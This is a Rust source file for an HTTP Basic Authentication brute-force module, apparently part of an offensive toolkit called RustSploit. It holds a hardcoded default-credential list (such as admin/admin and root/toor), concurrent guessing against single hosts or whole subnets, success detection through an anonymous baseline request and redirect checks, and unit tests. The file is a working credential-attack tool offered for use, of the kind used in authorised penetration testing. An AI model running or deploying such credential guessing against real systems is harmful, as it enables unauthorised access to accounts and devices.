//! HTTP Basic Auth credential probe — protocol logic only; harness concerns
//! (wordlists, streaming, retries, loot) live in `creds_helper` + the engine.
//!
//! Speed note: the unauthenticated baseline request (is this endpoint
//! actually Basic-protected?) is attempt-independent, so it is fetched once
//! per run and cached behind a mutex instead of doubling every attempt's
//! request count.

use anyhow::{Context, Result};
use std::sync::Arc;
use std::time::Duration;

use crate::module::{ModuleCtx, ModuleOutcome};
use crate::utils::LoginResult;
use crate::utils::creds_helper::{self, CredsRun};
use crate::utils::network::build_http_client;
use crate::utils::{cfg_prompt_default, cfg_prompt_yes_no};
use tokio::sync::Mutex;

const DEFAULT_HTTP_PORT: u16 = 80;
const DEFAULT_HTTPS_PORT: u16 = 443;

const DEFAULT_CREDENTIALS: &[(&str, &str)] = &[
    ("admin", "admin"),
    ("admin", "password"),
    ("admin", "1234"),
    ("admin", "12345"),
    ("admin", "123456"),
    ("admin", ""),
    ("root", "root"),
    ("root", "password"),
    ("root", "toor"),
    ("root", ""),
    ("user", "user"),
    ("user", "password"),
    ("test", "test"),
    ("guest", "guest"),
    ("manager", "manager"),
];

pub(crate) fn info() -> crate::module_info::ModuleInfo {
    crate::module_info::ModuleInfo {
        name: "HTTP Basic Auth Brute Force".to_string(),
        description: "Brute-force HTTP Basic Authentication using username/password wordlists. Supports HTTPS with invalid certificate acceptance, default credential testing, combo mode, concurrent connections, and subnet/mass scanning."
            .to_string(),
        authors: vec!["RustSploit Contributors".to_string()],
        references: vec![],
        disclosure_date: None,
        rank: crate::module_info::ModuleRank::Normal,
        default_port: Some(80),
    }
}

pub(crate) async fn run(ctx: &ModuleCtx) -> Result<ModuleOutcome> {
    // Module-specific prompts first (harvested by the scheduler's dry run
    // along with the helper's own wordlist prompts).
    let use_https = cfg_prompt_yes_no("use_https", "Use HTTPS?", false).await?;
    let url_path = cfg_prompt_default("url_path", "URL path to test", "/").await?;
    let url_path = if url_path.starts_with('/') {
        url_path
    } else {
        format!("/{url_path}")
    };
    let default_port = if use_https {
        DEFAULT_HTTPS_PORT
    } else {
        DEFAULT_HTTP_PORT
    };

    if ctx.is_cancelled() {
        return Ok(ModuleOutcome::ok());
    }

    // One shared client for the whole run (build_http_client caches by
    // timeout internally and reqwest clients are cheap Arc clones). The
    // per-attempt deadline comes from the helper's probe timeout and is set
    // per-request below, so the client-level timeout only needs to be a
    // sane upper bound. Skipped during prompt-harvest dry runs.
    let client = if ctx.prompt_only {
        None
    } else {
        Some(Arc::new(
            build_http_client(Duration::from_secs(60)).context("Failed to build HTTP client")?,
        ))
    };
    let scheme: &'static str = if use_https { "https" } else { "http" };
    // Baseline verdict cache: `Some(enforces_auth)` once any attempt has
    // observed the unauthenticated response. See module docs.
    let baseline: Arc<Mutex<Option<bool>>> = Arc::new(Mutex::new(None));
    let cancel = ctx.cancel.clone();

    creds_helper::run(
        ctx,
        CredsRun {
            service_name: "http-basic",
            default_port,
            source_module: "creds/generic/http_basic_bruteforce",
            defaults: DEFAULT_CREDENTIALS,
            password_only: false,
            skip_precheck: false,
        },
        move |host, port, user, pass, timeout| {
            let client = client.clone();
            let url_path = url_path.clone();
            let baseline = baseline.clone();
            let cancel = cancel.clone();
            async move {
                if cancel.is_cancelled() {
                    return LoginResult::Error {
                        message: "cancelled".to_string(),
                        retryable: false,
                    };
                }
                let Some(client) = client else {
                    return LoginResult::Error {
                        message: "HTTP client not initialized".to_string(),
                        retryable: false,
                    };
                };
                let base_url = crate::utils::sanitize::build_base_url(scheme, &host, port);
                let url = format!("{base_url}{url_path}");
                probe(&client, &url, &user, &pass, timeout, &baseline).await
            }
        },
    )
    .await
}

async fn probe(
    client: &reqwest::Client,
    url: &str,
    user: &str,
    pass: &str,
    timeout: Duration,
    baseline: &Mutex<Option<bool>>,
) -> LoginResult {
    // Baseline WITHOUT credentials, fetched once per run. If the endpoint
    // serves 2xx anonymously it is not Basic-protected, and a credentialed
    // 2xx proves nothing — every pair would be a false positive. Only when
    // the server challenges (401, or 403/407 on appliances that answer an
    // anonymous request that way) does a credentialed 2xx confirm a login.
    // A failed baseline is NOT cached: the next attempt retries the probe
    // instead of permanently downgrading to "unenforced".
    let enforces_auth = {
        let mut guard = baseline.lock().await;
        match *guard {
            Some(v) => v,
            None => match client.get(url).timeout(timeout).send().await {
                Ok(resp) => {
                    let status = resp.status().as_u16();
                    let v = matches!(status, 401 | 403 | 407);
                    *guard = Some(v);
                    v
                }
                Err(e) => {
                    return LoginResult::Error {
                        message: format!("HTTP baseline request failed: {e}"),
                        retryable: error_is_retryable(&e.to_string()),
                    };
                }
            },
        }
    };

    let response = match client
        .get(url)
        .timeout(timeout)
        .basic_auth(user, Some(pass))
        .send()
        .await
    {
        Ok(r) => r,
        Err(e) => {
            return LoginResult::Error {
                message: format!("HTTP request failed: {e}"),
                retryable: error_is_retryable(&e.to_string()),
            };
        }
    };

    let status = response.status().as_u16();
    let location = response.headers().get("location").map(|v| {
        // Lossy, like the old `to_str().unwrap_or("")`: a non-UTF8 Location
        // cannot contain an ASCII login keyword after replacement, so it
        // takes the same branch the empty string took.
        String::from_utf8_lossy(v.as_bytes()).to_string()
    });
    match http_verdict(status, enforces_auth, location.as_deref()) {
        Ok(true) => LoginResult::Success,
        Ok(false) => LoginResult::AuthFailed,
        Err(e) => {
            let message = e.to_string();
            LoginResult::Error {
                retryable: error_is_retryable(&message),
                message,
            }
        }
    }
}

/// Pure verdict for one credentialed response. `Ok(true)` = valid login,
/// `Ok(false)` = definitive auth failure, `Err` = transient/protocol fault
/// the engine may retry.
fn http_verdict(status: u16, enforces_auth: bool, location: Option<&str>) -> anyhow::Result<bool> {
    match status {
        // 2xx only confirms a login when the endpoint actually challenged
        // the anonymous baseline; otherwise it is the open endpoint talking.
        200..=299 => Ok(enforces_auth),
        401 => Ok(false),
        // 403 = authenticated but unauthorized (or still forbidden): not a
        // usable valid credential for this resource.
        403 => Ok(false),
        301 | 302 | 303 | 307 | 308 => {
            // A redirect only signals success when the endpoint enforced
            // auth (baseline 401). Apps redirecting ALL anonymous users to a
            // dashboard would otherwise mark every credential valid.
            if !enforces_auth {
                return Ok(false);
            }
            match location {
                Some(loc) => {
                    let loc = loc.to_lowercase();
                    Ok(!(loc.contains("login")
                        || loc.contains("auth")
                        || loc.contains("signin")
                        || loc.contains("sso")))
                }
                None => Err(anyhow::anyhow!(
                    "HTTP {status} redirect with no Location header"
                )),
            }
        }
        // Definitive non-auth negatives from a responding server: a clean
        // failure (resets the consecutive-error counter) instead of a
        // retryable Error that burns retries and trips lockout give-up.
        // 429/5xx fall through to Err, where they stay retryable.
        400 | 404 | 405 | 406 | 410 | 422 => Ok(false),
        _ => Err(anyhow::anyhow!("HTTP {status}")),
    }
}

/// Whether an HTTP failure is transient (connection/timeout) vs a definitive
/// TLS/auth-state (not worth retrying the same credentials).
fn error_is_retryable(msg: &str) -> bool {
    let lower = msg.to_lowercase();
    let definitive = lower.contains("401")
        || lower.contains("403")
        || lower.contains("unauthorized")
        || lower.contains("tls")
        || lower.contains("ssl")
        || lower.contains("certificate")
        || lower.contains("handshake");
    !definitive
}

/// Pre-flight validation: wordlist/credential-file paths and port values
/// that are already resolved (globals / API custom_prompts) are checked once,
/// so a bad option fails the run here instead of once per host.
async fn http_basic_bruteforce_pre_check(ctx: &crate::module::ModuleCtx) -> anyhow::Result<()> {
    crate::utils::precheck::validate_common(ctx).await
}

crate::register_native_module!(
    crate::module::Category::Creds,
    "generic/http_basic_bruteforce",
    native,
    pre_check = http_basic_bruteforce_pre_check
);

#[cfg(test)]
mod tests {
    use super::{error_is_retryable, http_verdict};

    #[test]
    fn verdict_2xx_requires_enforced_baseline() {
        // audit-allow: test
        assert_eq!(http_verdict(200, true, None).ok(), Some(true)); // audit-allow: test
        assert_eq!(http_verdict(204, false, None).ok(), Some(false)); // audit-allow: test
        assert_eq!(http_verdict(401, true, None).ok(), Some(false)); // audit-allow: test
        assert_eq!(http_verdict(403, true, None).ok(), Some(false)); // audit-allow: test
        assert_eq!(http_verdict(404, true, None).ok(), Some(false)); // audit-allow: test
    }

    #[test]
    fn verdict_redirects() {
        let r1 = http_verdict(302, false, Some("/dashboard")).ok();
        assert_eq!(r1, Some(false)); // audit-allow: test
        let r2 = http_verdict(302, true, Some("/dashboard")).ok();
        assert_eq!(r2, Some(true)); // audit-allow: test
        let r3 = http_verdict(302, true, Some("/login?next=/")).ok();
        assert_eq!(r3, Some(false)); // audit-allow: test
        assert!(http_verdict(302, true, None).is_err()); // audit-allow: test
        // Transient statuses stay retryable errors, not verdicts.
        assert!(http_verdict(503, true, None).is_err()); // audit-allow: test
        assert!(http_verdict(429, true, None).is_err()); // audit-allow: test
    }

    #[test]
    fn error_classification() {
        // audit-allow: test
        assert!(error_is_retryable("connection refused")); // audit-allow: test
        assert!(error_is_retryable("operation timed out")); // audit-allow: test
        assert!(!error_is_retryable("TLS handshake failure")); // audit-allow: test
        assert!(!error_is_retryable("HTTP 403")); // audit-allow: test
    }
}
